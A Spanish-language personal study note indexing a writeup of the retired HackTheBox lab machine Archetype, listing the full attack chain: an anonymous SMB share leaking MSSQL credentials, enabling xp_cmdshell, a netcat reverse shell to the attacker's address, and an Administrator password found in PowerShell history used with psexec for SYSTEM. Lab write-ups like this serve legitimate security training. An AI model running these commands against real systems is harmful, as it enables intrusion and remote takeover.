---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/starting-point"
formato: máquina
leido: 
aliases:
  - HTB Archetype
  - Archetype
tags:
  - plataforma/windows
  - dominio/post-explotacion
---

# @htb-archetype

## De qué va

Máquina **Archetype** de HackTheBox (Windows, Starting Point, dificultad Fácil, retirada). Cadena de servicio: un share SMB anónimo filtra la contraseña de una cuenta de servicio **MSSQL**, que es sysadmin → `xp_cmdshell` → RCE; el privesc es una credencial de Administrator olvidada en el **historial de PowerShell**.

Esto es la **nota índice del writeup** (literatura). El criterio de cada técnica vive en su nota; acá queda la cadena concreta. Datos de un box retirado = públicos, no caducan. Objetivo = `10.129.X.X`; atacante = `10.10.14.x`.

## Cadena en una línea

`nmap` (SMB + MSSQL + WinRM) → **SMB anónimo** share `backups` → `prod.dtsConfig` con `sql_svc:M3g4c0rp123` → **MSSQL** (sysadmin) → `xp_cmdshell` → reverse shell (`nc64.exe`) → **historial de PowerShell** (`ConsoleHost_history.txt`) con `administrator:MEGACORP_4dm1n!!` → `psexec` → SYSTEM.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[SMB - sesión nula e IPC$]] · [[SMB - matriz de referencia]]
>
> 1. `nmap -sC -sV` → **135/139/445** (SMB), **1433** (MSSQL 2017), **5985** (WinRM). Windows standalone.
> 2. `smbclient -N -L //10.129.X.X` → share **`backups`** sin `$`, accesible anónimo. Adentro `prod.dtsConfig` (config de SSIS).
> 3. El XML tiene la cadena de conexión en claro: `User ID=ARCHETYPE\sql_svc; Password=M3g4c0rp123`.

^recon

## Foothold — MSSQL xp_cmdshell

> **Técnica:** [[MSSQL - matriz de referencia]] · [[MOC - Shells]] · [[MOC - Transferencia de archivos]]
>
> 1. `impacket-mssqlclient ARCHETYPE/sql_svc:M3g4c0rp123@10.129.X.X -windows-auth`.
> 2. `SELECT IS_SRVROLEMEMBER('sysadmin')` → `1` → habilito ejecución: `EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;` (o `enable_xp_cmdshell`).
> 3. `xp_cmdshell 'whoami'` → `archetype\sql_svc`. Subo `nc64.exe` vía `powershell wget` desde `python3 -m http.server`, y `nc64 -e cmd.exe 10.10.14.x 4444`.
> 4. **Confirma:** reverse shell como `sql_svc`; `user.txt`.

^mssql

## Privesc — historial de PowerShell

> **Técnica:** [[Búsqueda de credenciales en Linux - matriz de referencia]] (análogo Windows: PS history) · [[Pass-the-hash]] (acá password)
>
> 1. Enum (`winPEAS`) apunta a `...\PSReadLine\ConsoleHost_history.txt`.
> 2. `type` del archivo → un `net use \\backup_server\share /user:administrator MEGACORP_4dm1n!!` olvidado.
> 3. **Confirma:** `impacket-psexec administrator@10.129.X.X` con `MEGACORP_4dm1n!!` → `nt authority\system`; `root.txt`.

^pshistory

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[MSSQL - matriz de referencia]] · [[SMB - sesión nula e IPC$]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-archetype`)
- [ ] Candidato a fila de matriz: **historial de PowerShell** (`ConsoleHost_history.txt`) como paso fijo del credential hunting en Windows — encaja en la futura *Enumeración de privesc Windows - matriz* (hueco conocido).

## Notas

Writeup índice, no monolito (anti-patrón en [[Estructura del vault]]). Archetype es el combo de servicio clásico: **config filtrada → MSSQL sysadmin → `xp_cmdshell`**, con un privesc de puro loot (el historial de la shell del admin anterior). Datos del box son de un retirado público: no es dato de cliente.
